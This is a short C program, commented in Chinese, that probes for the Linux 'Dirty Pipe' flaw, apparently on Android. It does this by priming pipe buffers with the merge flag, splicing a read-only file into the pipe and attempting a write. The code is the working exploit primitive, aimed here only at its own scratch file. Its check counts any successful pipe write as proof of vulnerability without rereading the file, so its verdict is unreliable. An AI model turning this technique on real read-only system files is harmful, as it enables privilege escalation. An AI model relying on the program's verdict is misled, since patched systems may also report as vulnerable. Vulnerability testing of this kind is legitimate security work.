#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sys/types.h>

int main(void) {
    const char *test = "/data/local/tmp/dp_target";
    const char *orig = "AAAAAAAA";

    /* 准备一个内容已知的测试文件 */
    int f = open(test, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (f < 0) { printf("CREATE_FAIL %s\n", strerror(errno)); return 2; }
    if (write(f, orig, 8) != 8) { printf("WRITE_FAIL\n"); close(f); return 2; }
    close(f);

    /* 只读打开 —— Dirty Pipe 的关键前提 */
    int fd = open(test, O_RDONLY);
    if (fd < 0) { printf("OPEN_FAIL %s\n", strerror(errno)); return 2; }

    int p[2];
    if (pipe(p) < 0) { printf("PIPE_FAIL\n"); return 2; }

    /* 填满再排空 pipe，使所有 buffer 带上 CAN_MERGE 标志 */
    int sz = fcntl(p[1], F_GETPIPE_SZ);
    if (sz <= 0) sz = 65536;
    char *buf = malloc(sz);
    memset(buf, 'B', sz);
    int total = 0, r;
    while (total < sz && (r = write(p[1], buf + total, sz - total)) > 0) total += r;
    total = 0;
    while (total < sz && (r = read(p[0], buf + total, sz - total)) > 0) total += r;

    /* splice 把文件页缓存挂到 pipe 上，offset 0 会保留 CAN_MERGE */
    loff_t off = 0;
    if (splice(fd, &off, p[1], NULL, 1, 0) < 0) {
        printf("SPLICE_BLOCKED %s\n", strerror(errno));
        close(fd);
        return 2;
    }

    /* 尝试写 —— 成功即漏洞存在 */
    char c = 'X';
    ssize_t n = write(p[1], &c, 1);
    if (n == 1) {
        printf("VULNERABLE\n");
        close(fd);
        return 0;
    }
    printf("BLOCKED errno=%d %s\n", errno, strerror(errno));
    close(fd);
    return 1;
}
